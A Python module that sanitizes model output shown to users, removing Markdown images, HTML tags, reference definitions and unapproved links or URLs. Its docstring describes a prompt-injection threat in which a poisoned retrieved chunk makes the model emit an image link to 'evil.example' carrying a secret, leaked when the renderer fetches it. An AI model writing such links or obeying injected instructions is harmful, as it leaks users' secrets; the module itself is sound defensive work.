"""Output sanitization (spec 7.9 C), run on everything shown to the user after verification.

The main threat is exfiltration: a poisoned chunk tells the model to write
![x](https://evil.example/?d=<secret>), and a Markdown renderer fetches the image,
sending the secret without a click. So:

- Markdown images and HTML tags are removed entirely (an <img> or <a> is a tag).
- Markdown links keep their text; the URL survives only if it is approved.
- Bare URLs (http, https, www., data:, javascript:) are replaced unless approved.
- Reference-style link definitions ("[1]: https://...") are removed.

Citations are not text from the model: they are built from verified chunk IDs, so
they need no sanitizing. Approved URLs match by prefix, so list them with a path,
e.g. "https://docs.example.com/".
"""

import re
from collections import Counter
from collections.abc import Sequence

REMOVED = "[link removed]"

_IMAGE = re.compile(r"!\[[^\]]*\]\([^)]*\)")
_LINK = re.compile(r"\[([^\]]*)\]\(\s*<?([^)\s>]*)>?(?:\s+\"[^\"]*\")?\s*\)")
_REF_DEF = re.compile(r"^\s*\[[^\]]+\]:\s*\S+.*$", re.MULTILINE)
_TAG = re.compile(r"</?[A-Za-z!][^>]*>")
_URL = re.compile(r"(?:\b(?:https?|ftp)://|\bwww\.|\b(?:data|javascript|vbscript):)[^\s<>\"')\]]*", re.IGNORECASE)


def _approved(url: str, approved: Sequence[str]) -> bool:
    return any(url.lower().startswith(a.lower()) for a in approved)


def sanitize(text: str, approved: Sequence[str] = ()) -> tuple[str, Counter]:
    """Return the cleaned text and counts of what was removed (images, links, tags, urls, refs)."""
    removed: Counter = Counter()
    text = text.replace("\x00", "")   # reserved below as a placeholder marker

    def image(m):
        removed["images"] += 1
        return ""

    def link(m):
        label, url = m.group(1), m.group(2)
        if url and _approved(url, approved):
            return m.group(0)
        removed["links"] += 1
        return label

    def ref(m):
        removed["refs"] += 1
        return ""

    def tag(m):
        removed["tags"] += 1
        return ""

    def url(m):
        if _approved(m.group(0), approved):
            return m.group(0)
        removed["urls"] += 1
        return REMOVED

    out = _IMAGE.sub(image, text)
    # Approved links are set aside so the bare-URL pass does not see their URLs.
    kept: list[str] = []

    def keep_link(m):
        s = link(m)
        if s == m.group(0):
            kept.append(s)
            return f"\x00{len(kept) - 1}\x00"
        return s
    out = _LINK.sub(keep_link, out)
    out = _REF_DEF.sub(ref, out)
    out = _TAG.sub(tag, out)
    out = _URL.sub(url, out)
    out = re.sub(r"\x00(\d+)\x00", lambda m: kept[int(m.group(1))], out)
    return out, removed
